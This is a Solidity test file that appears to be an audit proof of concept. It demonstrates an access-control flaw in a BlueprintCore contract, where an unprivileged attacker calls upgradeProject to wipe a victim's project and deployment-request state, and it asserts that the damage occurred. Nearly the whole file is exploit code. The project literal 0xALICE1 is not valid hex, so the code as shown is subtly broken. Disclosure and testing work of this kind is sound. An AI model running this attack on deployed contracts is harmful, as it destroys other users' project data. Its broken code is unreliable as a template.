// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_421_L05_r1 is ExhibitHarness {
    address alice = makeAddr("alice");
    address bob = makeAddr("bob");
    address privateWorker = makeAddr("privateWorker");

    bytes32 aliceProject;
    bytes32 aliceRequestID;

    function _setupAlice() private {
        vm.startPrank(alice);
        aliceProject = bytes32(uint256(0xALICE1));
        aliceRequestID = blueprint.createProjectIDAndPrivateDeploymentRequest(
            aliceProject, "base64Proposal", privateWorker, "https://server.example.com"
        );
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(bob);
        _victim(alice);

        // 1. Alice creates a project and a private deployment request
        _setupAlice();

        // sanity: the deployment request ID is recorded for the project
        (, bytes32 propId, bytes32[] memory depIds) = blueprint.getProjectInfo(aliceProject);
        assertTrue(depIds.length == 1, "setup: no deployment request recorded");
        assertTrue(propId == 0, "setup: unexpected proposal id");

        // 2. Unprivileged attacker Bob wipes Alice's project state via upgradeProject
        bytes memory data = abi.encodeCall(BlueprintCore.upgradeProject, (aliceProject));
        bool ok = _bypass("anyoneCanUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed: upgradeProject should be callable by anyone");

        // 3. Assert the harmful outcome: Alice's deployment request ID was nullified
        (, bytes32 propIdAfter, bytes32[] memory depIdsAfter) = blueprint.getProjectInfo(aliceProject);
        assertTrue(depIdsAfter.length == 0, "deployment request id not wiped");
        assertTrue(propIdAfter == 0, "proposal id not wiped");

        // The private worker's request state is orphaned from the project:
        // the project no longer references the request the worker was assigned.
        assertTrue(
            blueprint.requestDeploymentStatus(aliceRequestID).deployWorkerAddr == privateWorker,
            "worker state sanity"
        );
    }
}
